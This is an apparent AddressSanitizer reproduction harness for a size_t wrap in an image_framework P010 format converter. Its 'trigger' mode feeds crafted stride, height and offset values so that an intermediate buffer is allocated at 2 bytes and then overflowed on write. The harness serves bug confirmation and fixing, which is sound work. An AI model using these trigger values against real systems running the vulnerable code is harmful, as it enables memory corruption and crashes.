/* Equivalent ASan harness for the image_framework P010 intermediate-buffer budget wrap
 * (CWE-190 -> CWE-122).
 *
 * Case: image_framework_p010_budget_wrap
 * Defect: .../converter/src/image_format_convert_utils.cpp
 *   L770-771: midBufferSize = (size_t(uvOffset) + size_t(uvStride) * uvHeight) * 2;
 *             the size_t product wraps to 2 bytes, passes the ==0 / >600MB check at L772,
 *             and new uint8_t[2]() is allocated.
 *   L782 -> L166-168: NV12P010ToNV21P010SoftDecode writes dst[i] = src[i] for i < uvOffset
 *             (= 3) into that 2-byte heap buffer -> heap-buffer-overflow WRITE.
 *
 *   ./repro control   valid P010 plane geometry (uvStride=2, uvHeight=1, uvOffset=4)
 *   ./repro trigger   upstream regression geometry (uvStride=UINT32_MAX/2+2,
 *                     uvHeight=UINT32_MAX-1, uvOffset=3)
 */
#include "shim.h"

#include <cstring>

namespace OHOS {
namespace Media {

/* SoftDecode (ffmpeg/libyuv backend) stand-in: the trigger aborts in the swap helper
 * before reaching it; the control path only checks that the function returns true. */
static bool SoftDecode(const SrcConvertParam &, const DestConvertParam &)
{
    return true;
}

#include "extracted.inc"

}  // namespace Media
}  // namespace OHOS

using namespace OHOS::Media;

static int run_case(bool control)
{
    alignas(16) uint8_t src[64];
    alignas(16) uint8_t dstBuf[64];
    (void)memset(src, 0x11, sizeof(src));
    (void)memset(dstBuf, 0, sizeof(dstBuf));

    YUVDataInfo info;
    info.imageSize = {2, 2};
    info.yWidth = 2;
    info.yHeight = 2;
    info.yStride = 2;
    info.uvWidth = 1;
    if (control) {
        info.uvStride = 2;
        info.uvHeight = 1;
        info.uvOffset = 4;
    } else {
        info.uvStride = (UINT32_MAX / 2) + 2;  /* 0x80000001 */
        info.uvHeight = UINT32_MAX - 1;        /* 0xFFFFFFFE */
        info.uvOffset = 3;                     /* 0x00000003 */
    }

    DestConvertInfo dest;
    dest.width = 2;
    dest.height = 2;
    dest.format = PixelFormat::NV12;
    dest.allocType = AllocatorType::SHARE_MEM_ALLOC;
    dest.buffer = dstBuf;
    dest.bufferSize = sizeof(dstBuf);

    const size_t wrapped =
        (static_cast<size_t>(info.uvOffset) + static_cast<size_t>(info.uvStride) * info.uvHeight) * TWO_SLICES;
    fprintf(stderr,
        "[run] %s uvStride=0x%08X uvHeight=0x%08X uvOffset=%u -> midBufferSize=%zu\n",
        control ? "control" : "trigger", info.uvStride, info.uvHeight, info.uvOffset, wrapped);
    fflush(stderr);

    bool ok = YuvP010ToYuv(src, info, PixelFormat::YCRCB_P010, dest, PixelFormat::NV12);
    fprintf(stderr, "[run] YuvP010ToYuv returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return ok ? 0 : 1;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}
